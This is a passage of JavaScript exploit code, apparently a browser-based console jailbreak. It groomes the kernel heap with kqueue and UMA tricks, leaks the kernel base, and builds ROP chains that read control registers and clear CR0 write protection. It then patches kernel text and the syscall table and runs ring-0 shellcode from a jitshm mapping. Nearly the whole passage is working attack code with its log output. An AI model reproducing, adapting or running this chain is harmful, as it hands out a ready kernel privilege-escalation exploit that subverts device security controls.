      traceKqNow(4);
    }

    /* Stage 1: fake knote -> knlist callback SIGSETJMP_SAVE -> leak. */
    kqResetFake(kqPrev1, true);
    kqBuildChain([]);
    kqSaved.u8.fill(0x5a);
    const kqT1 = kqTrigger();
    const kqSrip = getQ(kqSaved, 0);
    const kqS13 = getQ(kqSaved, 0x28);
    const kqS14 = getQ(kqSaved, 0x30);
    if ((kqSrip.low & 0xfff) !== (0x8e6237 & 0xfff) ||
        kqSrip.hi < 0xffff8000 ||
        !sameAddr(kqS13, kqPair.yAddr) ||
        !sameAddr(kqS14, kqFake.at)) {
      report("OOB KQ STAGE1 FAIL t1=" + String(kqT1 && kqT1.i32) +
        " rip=" + hex(kqSrip) + " r13=" + hex(kqS13) +
        " r14=" + hex(kqS14) + " wantY=" + hex(kqPair.yAddr));
      return fail("kq stage1 did not reach the fake knote");
    }
    kqKbase = kqSrip.sub32(0x8e6237);
    if ((kqKbase.low & 0xfff) !== 0 || kqKbase.hi < 0xffff8000) {
      report("OOB KQ STAGE1 BAD KBASE " + hex(kqKbase));
      return fail("kq stage1 bad kbase");
    }
    report("OOB KQ STAGE1 LEAK kbase=" + hex(kqKbase) +
      " kq=" + hex(kqS13) + " rbp=" + hex(getQ(kqSaved, 0x18)));
    traceKqNow(1);

    /* Stage 2: read kq+0x98 = filedesc. */
    kqResetFake(kqPrev2, false);
    kqBuildChain([{ read: kqPair.yAddr.add32(0x98), out: kqOutPfd.at }]);
    const kqT2 = kqTrigger();
    kqPfd = getQ(kqOutPfd, 0);
    if (kqPfd.hi < 0xffff8000 || (kqPfd.low === 0 && kqPfd.hi === 0)) {
      report("OOB KQ STAGE2 FAIL t2=" + String(kqT2 && kqT2.i32) +
        " pfd=" + hex(kqPfd));
      return fail("kq stage2 failed to read filedesc");
    }
    report("OOB KQ STAGE2 pfd=" + hex(kqPfd));
    traceKqNow(2);

    /* Stage 3: read fd_ofiles, fd_ofileflags and fd_nfiles. */
    kqResetFake(kqPrev3, false);
    kqBuildChain([
      { read: kqPfd.add32(0x00), out: kqOutFiles.at },
      { read: kqPfd.add32(0x08), out: kqOutFlags.at },
      { read: kqPfd.add32(0x28), out: kqOutNfiles.at }
    ]);
    const kqT3 = kqTrigger();
    kqFdOfiles = getQ(kqOutFiles, 0);
    kqFdFlags = getQ(kqOutFlags, 0);
    const kqNfiles = getQ(kqOutNfiles, 0).low >>> 0;
    kqNFiles = kqNfiles;
    if (kqFdOfiles.hi < 0xffff8000 || kqFdFlags.hi < 0xffff8000 ||
        kqNfiles <= kqFakeFd) {
      report("OOB KQ STAGE3 FAIL t3=" + String(kqT3 && kqT3.i32) +
        " ofiles=" + hex(kqFdOfiles) + " oflags=" + hex(kqFdFlags) +
        " nfiles=" + kqNfiles + " fakeFd=" + kqFakeFd);
      return fail("kq stage3 bad fd table");
    }
    report("OOB KQ STAGE3 fd_ofiles=" + hex(kqFdOfiles) +
      " fd_ofileflags=" + hex(kqFdFlags) + " nfiles=" + kqNfiles);
    traceKqNow(2);

    /* Stage 4: read the qword containing fd_ofileflags[fakeFd]. */
    const kqFlagQOff = kqFakeFd & ~7;
    const kqFlagByte = kqFakeFd & 7;
    kqResetFake(kqPrev4, false);
    kqBuildChain([{ read: kqFdFlags.add32(kqFlagQOff), out: kqOutFlagsQ.at }]);
    const kqT4 = kqTrigger();
    kqFlagsNew.u8.set(kqOutFlagsQ.u8.subarray(0, 8), 0);
    const kqFlagsNeedClear = kqFlagsNew.u8[kqFlagByte] !== 0;
    if (kqFlagsNeedClear) kqFlagsNew.u8[kqFlagByte] = 0;
    const kqFlagsQ = getQ(kqFlagsNew, 0);
    report("OOB KQ STAGE4 flagsQ=" + hex(getQ(kqOutFlagsQ, 0)) +
      " needClear=" + (kqFlagsNeedClear ? 1 : 0) +
      " t4=" + String(kqT4 && kqT4.i32));
    traceKqNow(2);

    /* Stage 5: install fd_ofiles[fakeFd] = fakeFile and, if needed, clear
       the flag byte via a read-modify-write of the flags qword. */
    kqResetFake(kqPrev5, false);
    const kqInstall = [{ write: kqFdOfiles.add32(kqFakeFd * 8), val: fakeFile.at }];
    if (kqFlagsNeedClear)
      kqInstall.push({ write: kqFdFlags.add32(kqFlagQOff), val: kqFlagsQ });
    kqBuildChain(kqInstall);
    const kqT5 = kqTrigger();
    kqFakeInstalled = true;
    report("OOB KQ STAGE5 installed fd=" + kqFakeFd +
      " flags19=" + (kqFlagsNeedClear ? "cleared" : "0") +
      " t5=" + String(kqT5 && kqT5.i32));
    traceKqNow(2);

    /* Let the fake-file read root save its kernel frame. */
    rr = sc(SYS_read, readArgs);
  } else {
    if (umaExact) {
    if (henRequested) {
      umaSlotAddr = umaState.henSlot;
      report("OOB UMA HEN_EXACT phase=" + umaState.phase +
        " addr=" + hex(umaSlotAddr));
    } else {
      report("OOB UMA EXACT phase=" + umaState.phase +
        " q=" + (umaState.qpos + 1) + "/" + umaState.queue.length +
        " batch=" + umaCand + " addr=" + hex(umaCandAddr) +
        " f=" + umaState.fCount);
      const cd = umaDeleteBatch(umaState, umaCand);
      if (!cd.ok) {
        umaState.fatal = true;
        umaRestorePin(umaState);
        try { sc(SYS_close, [so]); } catch (_) {}
        report("OOB UMA ABORT candidate delete failed: " + cd.reason +
          (cd.errs ? " errs=" + cd.errs.join(",") : ""));
        return fail("uma candidate delete failed: " + cd.reason);
      }
      umaDel = cd;
      umaSlotAddr = umaCandAddr;
    }
  } else {
    report("OOB TRIGGER exact R=0x200 Route A request; OOB payload targets fd_ofiles/fd_nfiles");
  }
  if (!umaExact && aioState && !aioState.hit) {
    aioDel = aioDeleteNext();
    if (!aioDel.ok) {
      report("OOB ABORT aio batch delete failed: " + aioDel.reason +
        " next=" + aioDel.next + "/" + aioDel.held +
        (aioDel.errs ? " errs=" + aioDel.errs.join(",") : ""));
      try { sc(SYS_close, [so]); } catch (_) {}
      return { ok: false, reason: "aio-delete-failed", aio: aioSnapshot() };
    }
  }
  if (umaExact) {
    const p1 = await umaProbeSlot("verify1", umaSlotAddr);
    if (!p1.ok) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      report("OOB UMA ABORT placement verify1: " + p1.reason +
        " addr=" + hex(umaSlotAddr));
      return fail("uma placement verify1: " + p1.reason);
    }
    if (!henRequested) {
      const f = umaState.fCount;
      if (f === 1) {
        const dr = umaAllocBatch(umaState, false);
        if (!dr.ok) {
          umaState.fatal = true;
          umaRestorePin(umaState);
          try { sc(SYS_close, [so]); } catch (_) {}
          report("OOB UMA ABORT drain allocation failed: " + dr.reason);
          return fail("uma drain allocation failed: " + dr.reason);
        }
        umaDrainIdx = dr.index;
      } else if (f !== 0) {
        umaState.fatal = true;
        umaRestorePin(umaState);
        try { sc(SYS_close, [so]); } catch (_) {}
        report("OOB UMA ABORT bad fcount=" + f);
        return fail("uma bad fcount=" + f);
      }
    }
    const p2 = await umaProbeSlot("verify2", umaSlotAddr);
    if (!p2.ok) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      report("OOB UMA ABORT placement verify2: " + p2.reason +
        " addr=" + hex(umaSlotAddr));
      return fail("uma placement verify2: " + p2.reason);
    }
  }
    wr = sc(SYS_write, writeArgs);
    /* No logging/other fd use may happen between the OOB write and this read. */
    rr = sc(SYS_read, readArgs);
  }

  /* The first read must have reached our fake fd19 and run sigsetjmp. */
  const savedR12 = getQ(fakeFile, 0x20);
  const savedR14 = getQ(fakeFile, 0x30);
  if (!sameAddr(savedR12, fakeFile.at) || (savedR14.low === 0 && savedR14.hi === 0)) {
    if (kqRequested) {
      report("OOB KQ NO-SETJMP-CONTEXT: fake-fd read did not reach fakeFile" +
        " (wr=" + String(wr && wr.i32) + " rd=" + String(rr && rr.i32) +
        " fakeFd=" + kqFakeFd + " kqFd=" + kqFd + ")");
      if (umaState) umaState.fatal = true;
      try { sc(SYS_close, [so]); } catch (_) {}
      umaRestorePin(umaState);
      const kqf = fail("kq fake-fd read failed (fakeFd=" + kqFakeFd + ")");
      kqf.kq = 1;
      kqf.kbase = kqKbase ? hex(kqKbase) : "none";
      kqf.kqAddr = kqPair ? hex(kqPair.yAddr) : "none";
      return kqf;
    }
    report("OOB NO-SETJMP-CONTEXT: exact read did not reach the fake fd19/fops path" +
      " (wr=" + String(wr && wr.i32) + " rd=" + String(rr && rr.i32) + ")");
    /* Diagnostic: if our fd table was replaced, low fds 0..8 and the route
       socket's fd are now EBADF.  Do not probe fd19 (fake file entry). */
    const probeFds = [0, 1, 2, 3, 4, 5, 6, 7, 8];
    if (typeof so === "number" && so >= 0 && so <= 18 && so !== 19)
      probeFds.push(so);
    let postFd = null;
    try { postFd = probeLowFds(probeFds); }
    catch (e) {
      report("OOB POST FD CHECK probe-error=" + String(e) + " (fd19 skipped)");
    }
    if (postFd) {
      report("OOB POST FD CHECK ok=" + (postFd.ok ? 1 : 0) +
        " open=" + fdList(postFd.open) +
        (postFd.errs && postFd.errs.length
          ? " errs=" + postFd.errs.join(",") : "") +
        (postFd.ok ? "" : " reason=" + postFd.reason) +
        " (fd19 skipped)");
    }
    const fHit = !!(postFd && postFd.ok && postFd.open.length === 0);
    const wrOk = !!(wr && wr.i32 === 0x200);
    if (fHit && aioProbeState) aioProbeState.hit = true;
    if (umaExact) {
      if (fHit) {
        umaState.fatal = true;
        umaState.hit = true;
      } else if (!wrOk || !postFd || !postFd.ok) {
        umaState.fatal = true;
      } else if (henRequested) {
        umaState.fatal = true;
      } else {
        umaState.qpos++;
        umaState.phase = "MAPPED";
        umaState.fCount = 1;
      }
      if (umaState.fatal) umaRestorePin(umaState);
      if (henRequested) {
        report("OOB UMA HEN_WALK phase=" + umaState.phase +
          " hit=" + (fHit ? 1 : 0) + " wrOk=" + (wrOk ? 1 : 0) +
          " fatal=" + (umaState.fatal ? 1 : 0) +
          " drain=" + (umaDrainIdx >= 0 ? umaDrainIdx : -1));
      } else {
        report("OOB UMA WALK q=" + umaState.qpos + "/" +
          umaState.queue.length + " phase=" + umaState.phase +
          " hit=" + (fHit ? 1 : 0) + " wrOk=" + (wrOk ? 1 : 0) +
          " fatal=" + (umaState.fatal ? 1 : 0) +
          " drain=" + (umaDrainIdx >= 0 ? umaDrainIdx : -1));
      }
    } else if (aioState) {
      report("OOB AIO WALK next=" + aioState.next + "/" + aioState.held +
        " hit=" + (aioState.hit ? 1 : 0) +
        " deleted=" + (aioDel && aioDel.ok && !aioDel.skipped ? 1 : 0) +
        (aioPoll && aioPoll.states && aioPoll.states.length
          ? " poll=" + aioPoll.states.join(",") : ""));
    }
    if (fHit) {
      report("OOB F-HIT: post-FD check found no low fds; the OOB hit F " +
        "but the fake-fd read failed");
    }
    try { sc(SYS_close, [so]); } catch (_) {}
    return { ok: false, reason: "no-setjmp-context",
             aio: umaExact ? umaSnapshot(umaState) : aioSnapshot(),
             fHit: fHit };
  }

  if (aioProbeState) aioProbeState.hit = true;
  if (umaExact) {
    umaState.hit = true;
    umaState.fatal = true;
    if (kqRequested) umaState.phase = "KQ_CONSUMER";
  }

  /* Copy the frame before rebuilding fakeFile.  The read root's f_count xadd
     overwrote only jmp_buf+0x28 (saved r13); restore the saved r13=0 in the
     return copy. */
  savedJmp.u8.set(fakeFile.u8.subarray(0, 0x60));
  savedJmp.dv.setUint32(0x28, 0, true);
  savedJmp.dv.setUint32(0x2c, 0, true);

  const td = savedR14;
  const uio = getQ(fakeFile, 0x38);
  /* The saved RIP is the return after the read root's fops call:
     kernel static VA 0xa0b21d after the call at 0xa0b21b. */
  const savedRip = getQ(fakeFile, 0x00);
  const kbase = savedRip.sub32(0xa0b21d);
  if (kqRequested && (!kqKbase || !sameAddr(kbase, kqKbase))) {
    report("OOB KQ KBASE MISMATCH kq=" + (kqKbase ? hex(kqKbase) : "none") +
      " read=" + hex(kbase));
    try { sc(SYS_close, [so]); } catch (_) {}
    umaRestorePin(umaState);
    const kbf = fail("kq kbase mismatch");
    kbf.kq = 1;
    return kbf;
  }
  if (kqRequested)
    report("OOB KQ KBASE MATCH " + hex(kbase));
  const fTypeFlag = Q(1, 3);
  const fcw = 0x037f;

  const setupPivot = function () {
    /* Rebuild fakeFile as the siglongjmp jmp_buf and as a valid fake file. */
    fakeFile.u8.fill(0);
    putQ(fakeFile.dv, 0x00, POP_RDI_RBP);
    putQ(fakeFile.dv, 0x08, opsPivot.at);
    putQ(fakeFile.dv, 0x10, ropStack.at);
    putQ(fakeFile.dv, 0x18, 0);
    putQ(fakeFile.dv, 0x20, fTypeFlag);
    putQ(fakeFile.dv, 0x28, 0x1000);
    putQ(fakeFile.dv, 0x30, td);
    putQ(fakeFile.dv, 0x38, uio);
    fakeFile.dv.setUint16(0x40, fcw, true);
  };

  const runStage = function (dest, src, len) {
    setupPivot();
    ropStack.u8.fill(0);
    const q = function (i, v) { putQ(ropStack.dv, i * 8, v); };
    q(0, POP_RDI_RBP);
    q(1, dest); q(2, 0);
    q(3, POP_RSI_RBP);
    q(4, src); q(5, 0);
    q(6, POP_RDX);
    q(7, len);
    q(8, memcpyAddr);
    q(9, POP_RDI_RBP);
    q(10, savedJmp.at); q(11, 0);
    q(12, POP_RSI_RBP); q(13, 0); q(14, 0);
    q(15, SIGLONGJMP_PIVOT);

    sc(SYS_read, readArgs);
  };

  const runReadControl = function (gadget, dest) {
    setupPivot();
    ropStack.u8.fill(0);
    const q = function (i, v) { putQ(ropStack.dv, i * 8, v); };
    q(0, POP_RDI_RBP);
    q(1, dest); q(2, 0);
    q(3, gadget);                       /* mov rax,cr4|cr3; ...; pop rbp; ret */
    q(4, 0);
    q(5, kbase.add32(0x82f24b));         /* mov [rdi],rax; pop rbp; ret */
    q(6, 0);
    q(7, POP_RDI_RBP);
    q(8, savedJmp.at); q(9, 0);
    q(10, POP_RSI_RBP); q(11, 0); q(12, 0);
    q(13, SIGLONGJMP_PIVOT);
    sc(SYS_read, readArgs);
  };

  const runWpTestChain = function (cr4, cr0Clear, cr0Set) {
    setupPivot();
    ropStack.u8.fill(0);
    const q = function (i, v) { putQ(ropStack.dv, i * 8, v); };
    /* 1. set td_critnest = 2 so the CR0 gadget tail's critical_exit
          takes the simple decrement path and returns to us.
       2. clear CR0.WP via the misaligned 0xa34e61 entry; its WP check
          tests r9 (0x10000) while rcx carries the cleared CR0.
       3. read CR0 while clear, then restore CR0.WP via 0x96cc7d.
       4. restore the original td_critnest and return to savedJmp. */
    q(0, WK.popRdi);
    q(1, td.add32(0x3fc));
    q(2, WK.popRsi);
    q(3, wpCritSetBuf.at);
    q(4, WK.popRdx);
    q(5, 4);
    q(6, memcpyAddr);
    q(7, WK.popR8);
    q(8, cr4);
    q(9, WK.popRcx);
    q(10, cr0Clear);
    q(11, WK.popR9);
    q(12, 0x10000);
    q(13, kbase.add32(0xa34e61));
    /* 0xa34e61 skips q14..q18, pops q19..q24, then jmp 0xb660d0. */
    q(25, WK.popRdi);
    q(26, wpVerifyBuf.at);
    q(27, kbase.add32(0x90fd60));
    q(28, 0);
    q(29, kbase.add32(0x82f24b));
    q(30, 0);
    q(31, WK.popRax);
    q(32, cr0Set);
    q(33, kbase.add32(0x96cc7d));
    q(34, 0);
    q(35, POP_RDI_RBP);
    q(36, td.add32(0x3fc));
    q(37, 0);
    q(38, WK.popRsi);
    q(39, wpCritOrigBuf.at);
    q(40, WK.popRdx);
    q(41, 4);
    q(42, memcpyAddr);
    q(43, WK.popRdi);
    q(44, savedJmp.at);
    q(45, WK.popRsi);
    q(46, 0);
    q(47, SIGLONGJMP_PIVOT);
    sc(SYS_read, readArgs);
  };

  const runHenPatchChain = function (henBase, cr0Clear, cr0Set, patchSites) {
    setupPivot();
    ropStack.u8.fill(0);
    let p = 0;
    const q = function (v) { putQ(ropStack.dv, p * 8, v); p++; };
    /* Keep interrupts off for the whole pivoted-stack chain. */
    q(kbase.add32(HEN_CLI_RVA));
    /* 0x7138b4 is `mov cr0,rax; jmp 0x7138f9` where 0x7138f9 is
       `leave; ret`.  Set RBP to a frame inside this ROP stack so the
       leave/ret returns to the first patch-write qword.  This avoids the
       0xa34e61 gadget's jmp into critical_exit entirely (that C path runs
       on the pivoted userland stack and trips the kernel canary). */
    const leaveIdx = p + 6;
    q(POP_RDI_RBP);
    q(0);
    q(ropStack.at.add32(leaveIdx * 8));
    q(WK.popRax);
    q(cr0Clear);
    q(kbase.add32(0x7138b4));
    q(0);                       /* RBP popped by the leave */
    for (let i = 0; i < patchSites.length; i++) {
      q(POP_RDI_RBP);
      q(henBase.add32(patchSites[i].rva));
      q(0);
      q(WK.popRsi);
      q(henPatchData.at.add32(patchSites[i].off));
      q(WK.popRdx);
      q(patchSites[i].len);
      q(memcpyAddr);
    }
    q(WK.popRax);
    q(cr0Set);
    q(kbase.add32(0x96cc7d));
    q(0);
    q(WK.popRdi);
    q(savedJmp.at);
    q(WK.popRsi);
    q(0);
    q(SIGLONGJMP_PIVOT);
    sc(SYS_read, readArgs);
  };

  const buildHenPatches = function (henBase) {
    const sites = [];
    let off = 0;
    const add = function (rva, bytes) {
      if (off + bytes.length > henPatchData.u8.length)
        throw new Error("patch data overflow at rva 0x" + rva.toString(16));
      henPatchData.u8.set(bytes, off);
      sites.push({ rva: rva, off: off, len: bytes.length });
      off += bytes.length;
    };
    for (let i = 0; i < henTable.TEXT_SITES.length; i++) {
      const s = henTable.TEXT_SITES[i];
      add(s[0], hexBytes(s[2]));
    }
    for (let i = 0; i < henTable.SYSENT_SITES.length; i++) {
      const s = henTable.SYSENT_SITES[i];
      if (s[1] === null)
        add(s[0], u64Bytes(henBase.add32(henTable.KEXEC_GADGET >>> 0)));
      else
        add(s[0], hexBytes(s[2]));
    }
    return sites;
  };

  /* Gate-only prepatch. The sysent table is read-only RELRO, so the caller
     writes these three fields through per-field CR0.WP-clear chains. */
  const buildKexecGatePatches = function (henBase) {
    const sites = [];
    let off = 0;
    const add = function (rva, bytes) {
      if (off + bytes.length > henPatchData.u8.length)
        throw new Error("gate data overflow at rva 0x" + rva.toString(16));
      henPatchData.u8.set(bytes, off);
      sites.push({ rva: rva, off: off, len: bytes.length });
      off += bytes.length;
    };
    /* Static fields first; publish sy_call last so syscall 11 does not
       become the gate until every other field is already in place. */
    for (let i = 0; i < GATE_SYSENT_SITES.length; i++) {
      const s = GATE_SYSENT_SITES[i];
      if (s[1] !== null) add(s[0], hexBytes(s[2]));
    }
    for (let i = 0; i < GATE_SYSENT_SITES.length; i++) {
      const s = GATE_SYSENT_SITES[i];
      if (s[1] === null)
        add(s[0], u64Bytes(henBase.add32(GATE_KEXEC_RVA)));
    }
    return sites;
  };

  /* Map an executable room (jitshm first, anonymous fallback), place the
     direct syscall-11 gate and the 14.05 HEN shellcode, invoke the gate, and
     return the completion sigil.  This follows wobkot's post_jailbreak
     pattern: jitshm-backed executable memory + a syscall gate whose
     jmp qword ptr [rsi] lands on the shellcode; the shellcode applies all
     25 text sites and sysent[11] in ring 0 instead of dozens of ROP chains. */
  const runHenShellcode = function (henBase, stock661) {
    if (!henBase || !stock661)
      throw new Error("missing henBase/stock661 state");
    const scBytes = hexBytes(HEN_SC_HEX);
    if (scBytes.length !== HEN_SC_LEN)
      throw new Error("blob length " + scBytes.length + " != " + HEN_SC_LEN);
    const size = HEN_SC_ROOM_SIZE;
    const badMap = function (v) {
      return !v || ((v.low >>> 0) === 0xffffffff &&
                    (v.hi >>> 0) === 0xffffffff) ||
             ((v.low >>> 0) === 0 && (v.hi >>> 0) === 0);
    };
    let room = null, how = "";
    /* wobkot post_jailbreak(): jitshm_create(0, size, PROT7) + mmap at
       0x9_20100000 with MAP_SHARED|MAP_FIXED, then copy the ring-0 blob.
       Anonymous RWX is only a fallback; pre-HEN W^X may leave it NX. */
    const jitPat = [0x48, 0xc7, 0xc0, 0x15, 0x02, 0x00, 0x00,
                    0x49, 0x89, 0xca, 0x0f, 0x05];
    let jitOk = true;
    for (let i = 0; i < jitPat.length; i++) {
      if (((p.read1(A(HEN_JITSHM_STUB_RVA + i)) & 0xff)) !== jitPat[i]) {
        jitOk = false;
        break;
      }
    }
    if (jitOk) {
      let jfd = -1;
      try {
        const jr = env.callAddr(A(HEN_JITSHM_STUB_RVA), [0, size, 7]);
        jfd = (jr && jr.i32 !== undefined) ? (jr.i32 | 0) : -1;
      } catch (_) { jfd = -1; }
      if (jfd >= 0) {
        const kmap = Q(HEN_KEXEC_MAP_LO, HEN_KEXEC_MAP_HI);
        let mr = null;
        try {
          mr = sc(477, [kmap, size, 7, 0x11, jfd, Q(0, 0)]);
        } catch (_) { mr = null; }
        if (!badMap(mr)) {
          room = Q(mr.low >>> 0, mr.hi >>> 0);
          how = (room.low === HEN_KEXEC_MAP_LO &&
                 room.hi === HEN_KEXEC_MAP_HI) ?
            "jitshm-fixed" : "jitshm-fixed-other";
        } else {
          /* The fixed reference address was unavailable.  Any jitshm
             mapping is executable, and this blob is position independent. */
          try {
            mr = sc(477, [Q(0, 0), size, 7, 0x1, jfd, Q(0, 0)]);
          } catch (_) { mr = null; }
          if (!badMap(mr)) {
            room = Q(mr.low >>> 0, mr.hi >>> 0);
            how = "jitshm-any";
          } else {
            try { sc(6, [jfd]); } catch (_) {}
          }
        }
      }
    }
    if (!room) {
      /* Last-resort anonymous mapping.  Pre-HEN anonymous memory may be
         non-executable; report how so any failure is attributable. */
      let mr = null;
      try {
        mr = sc(477, [Q(0, 0), size, 7, 0x1002,
                      Q(0xffffffff, 0xffffffff), Q(0, 0)]);
      } catch (_) { mr = null; }
      if (!badMap(mr)) {
        room = Q(mr.low >>> 0, mr.hi >>> 0);
        how = "anon-rwx";
      } else {
        try {
          mr = sc(477, [Q(0, 0), size, 3, 0x1002,
                        Q(0xffffffff, 0xffffffff), Q(0, 0)]);
        } catch (_) { mr = null; }
        if (badMap(mr)) throw new Error("mmap room failed");
        room = Q(mr.low >>> 0, mr.hi >>> 0);
        const pr = sc(74, [room, size, 7]);
        if ((pr.low >>> 0) !== 0 || (pr.hi >>> 0) !== 0)
          throw new Error("mprotect +X rc=" + (pr.low >>> 0));
        how = "anon-rw+mprotect";
      }
    }
    const sigAt = room.add32(HEN_SC_SIGIL_OFF);
    const sigBytes = u64Bytes(sigAt);
    const replaceAll = function (pat, rep, want, name) {
      let count = 0;
      for (let i = 0; i + pat.length <= scBytes.length; ) {
        let match = true;
        for (let j = 0; j < pat.length; j++) {
          if (scBytes[i + j] !== pat[j]) { match = false; break; }
        }
        if (match) {
          for (let j = 0; j < rep.length; j++) scBytes[i + j] = rep[j];
          count++;
          i += pat.length;
        } else {
          i++;
        }
      }
      if (count !== want)
        throw new Error(name + " placeholders " + count + "/" + want);
    };
    /* Both success and failure paths write the same sigil address. */
    replaceAll(hexBytes(HEN_SC_SIGIL_PLACEHOLDER), sigBytes, 2, "sigil");
    /* Embedded stock sysent[661] fields and caller henBase for the blob's
       own restore path. */
    replaceAll(hexBytes(HEN_SC_STOCK_FIELDS_PLACEHOLDER),
      u64Bytes({ low: stock661.narg >>> 0, hi: stock661.thrcnt >>> 0 }),
      1, "stock-fields");
    replaceAll(hexBytes(HEN_SC_STOCK_SYSCALL_PLACEHOLDER),
      u64Bytes(stock661.call), 1, "stock-syscall");
    replaceAll(hexBytes(HEN_SC_HENBASE_PLACEHOLDER),
      u64Bytes(henBase), 1, "henbase");
    for (let i = 0; i < scBytes.length; i++)
      p.write1(room.add32(i), scBytes[i] & 0xff);
    p.write4(sigAt, 0);
    const h0 = p.read4(room) >>> 0;
    const wantH0 = ((scBytes[0] | (scBytes[1] << 8) |
                     (scBytes[2] << 16) | (scBytes[3] << 24)) >>> 0);
    if (h0 !== wantH0)
      throw new Error("blob copy mismatch " + hex(h0) + "/" + hex(wantH0));
    report("OOB HEN SHELLCODE map via=wobkot how=" + how +
      " room=" + hex(room) + " size=0x" + size.toString(16) +
      " blob=" + scBytes.length);
    /* wobkot calls fn.kexec.invoke(mapping_addr): NativeFunction(0x295) ->
       libkernel_web syscall-661 stub at 0x2cb40.  sysent[661] is currently
       the temporary ff26 jmp [rsi] gate, and argument 0 is this room. */
    let kret = null;
    try {
      const kr = env.callAddr(A(HEN_KEXEC_STUB_RVA), [room]);
      kret = (kr && kr.i32 !== undefined) ? (kr.i32 | 0) : null;
    } catch (ke) {
      throw new Error("kexec call: " + String(ke && ke.message ? ke.message : ke) +
        " (temporary sysent[661] may still be armed; cold boot required)");
    }
    const sigil = p.read4(sigAt) >>> 0;
    report("OOB HEN KEXEC stub=0x" + HEN_KEXEC_STUB_RVA.toString(16) +
      " arg=" + hex(room) + " ret=" + String(kret) +
      " sigil=0x" + sigil.toString(16));
    return { room: room, sigil: sigil, how: how, ret: null, kret: kret };
  };

  /* td->td_proc (+8), then proc->p_fd (+0x48). */
  runStage(leakBuf.at, td.add32(8), 8);
  const proc = getQ(leakBuf, 0);
  if (proc.low === 0 && proc.hi === 0)
    return { ok: false, reason: "no-proc" };

  runStage(leakBuf.at, proc.add32(0x48), 8);
  const fdp = getQ(leakBuf, 0);
  if (fdp.low === 0 && fdp.hi === 0)
    return { ok: false, reason: "no-fdp" };
  if (kqRequested) {
    if (!kqPfd || !sameAddr(fdp, kqPfd)) {
      report("OOB KQ FDP MISMATCH stage2=" + (kqPfd ? hex(kqPfd) : "none") +
        " consumer=" + hex(fdp));
      try { sc(SYS_close, [so]); } catch (_) {}
      umaRestorePin(umaState);
      const ff = fail("kq fdp mismatch");
      ff.kq = 1;
      return ff;
    }
    report("OOB KQ KARW R fd_ofiles=" + hex(kqFdOfiles) +
      " fakeFd=" + kqFakeFd + " fd_ofiles_entry=" + hex(kqFdOfiles.add32(kqFakeFd * 8)));
  }

  const kbaseOk = (kbase.low & 0xfff) === 0;
  let cr4 = null, cr3 = null, cr0raw = null, crit = null, tdFlag = null;
  if (kbaseOk && !notifyRequested) {
    if (elfldrRequested) {
      /* The gate/notify paths only need CR0.  Do not spend four extra kernel
         ROP triggers on CR4/CR3/crit/flag diagnostics: one failed KARW
         trigger panics the console before the next step. */
      runReadControl(kbase.add32(0x90fd60), cr0Buf.at);
      cr0raw = getQ(cr0Buf, 0);
      crit = 0;
      tdFlag = 0;
    } else {
    /* 0x9fafdf: mov rax,cr4; or rax,0x100; mov cr4,rax; pop rbp; ret
       0x864669: mov rax,cr3; mov cr3,rax; pop rbp; ret */
    runReadControl(kbase.add32(0x9fafdf), cr4Buf.at);
    cr4 = getQ(cr4Buf, 0);
    runReadControl(kbase.add32(0x864669), cr3Buf.at);
    cr3 = getQ(cr3Buf, 0);
    /* 0x90fd60: mov rax,cr0; sete al; pop rbp; ret.  AL is clobbered;
       the high bits and CR0.WP (bit 16) remain intact. */
    runReadControl(kbase.add32(0x90fd60), cr0Buf.at);
    cr0raw = getQ(cr0Buf, 0);
    /* Thread state used by the critical-exit tail of the CR0.WP gadget. */
    runStage(critBuf.at, td.add32(0x3fc), 4);
    crit = critBuf.dv.getUint32(0, true);
    runStage(flagBuf.at, td.add32(0xfa), 1);
    tdFlag = flagBuf.u8[0];
    }
  }

  /* Kqueue mode: emit the kernel R/W evidence before any repair step.  Then
     repair the active knote queue and rebuild the process fd_kqlist so that a
     later close/reload drops the legitimate pipe knote cleanly instead of
     hitting 0x8e91d0's TAILQ integrity panic (or orphaning other kqueues). */
  if (kqRequested && kqFakeInstalled) {
    report("OOB KQ KARW R/W ok=1 fd_ofiles[" + kqFakeFd + "]=installed" +
      " fdp=" + hex(fdp) + " td=" + hex(td) + " kbase=" + hex(kbase) +
      " kbaseAlign=" + (kbaseOk ? 1 : 0) +
      ((kbaseOk && !notifyRequested)
        ? (" cr0raw=" + hex(cr0raw) +
           (elfldrRequested ? "" :
             (" cr4=" + hex(cr4) + " cr3=" + hex(cr3) +
              " crit=0x" + (crit >>> 0).toString(16) +
              " flag=0x" + (tdFlag >>> 0).toString(16))))
        : (notifyRequested
            ? " cr0raw=skip"
            : " cr4=skip cr3=skip cr0raw=skip crit=skip flag=skip")));
    traceKqNow(2);
    /* Repair immediately: yielding here lets the WebProcess open/close fds
       or run GC while the fake kqueue state is still delicate. */
    try {
      const isKptr = function (v) {
        return v && ((v.low >>> 0) !== 0) && ((v.hi >>> 0) >= 0xffff8000);
      };
      const rdq = function (addr) {
        runStage(leakBuf.at, addr, 8);
        return getQ(leakBuf, 0);
      };
      const wrq = function (addr, val) {
        let src = kqZero.at;
        if (val && (val.low !== 0 || val.hi !== 0)) {
          putQ(kqFlagsNew.dv, 0, val);
          src = kqFlagsNew.at;
        }
        runStage(addr, src, 8);
      };
      if (!kqPipe || !kqPair)
        throw new Error("missing kqueue/pipe context");

      const headBefore = rdq(fdp.add32(0x68));
      const pipeFile = rdq(kqFdOfiles.add32(kqPipe.rfd * 8));
      if (!isKptr(pipeFile))
        throw new Error("pipe file pointer invalid " + hex(pipeFile));
      const pipeObj = rdq(pipeFile);
      if (!isKptr(pipeObj))
        throw new Error("pipe f_data invalid " + hex(pipeObj));
      const legit = rdq(pipeObj.add32(0x68));
      if (!isKptr(legit))
        throw new Error("pipe knote invalid " + hex(legit));

      wrq(legit.add32(0x18), Q(0, 0));
      wrq(legit.add32(0x20), kqPair.yAddr.add32(0x30));
      wrq(kqPair.yAddr.add32(0x30), legit);
      wrq(kqPair.yAddr.add32(0x38), legit.add32(0x18));
      wrq(kqPair.yAddr.add32(0x40), Q(1, 0));

      const others = [];
      const seen = Object.create(null);
      const addOther = function (k) {
        if (!isKptr(k) || sameAddr(k, kqPair.yAddr)) return;
        const key = (k.hi >>> 0).toString(16) + ":" +
          (k.low >>> 0).toString(16);
        if (seen[key]) return;
        seen[key] = 1;
        others.push(k);
      };
      const fdLimit = Math.min(kqNFiles || 0, 128);
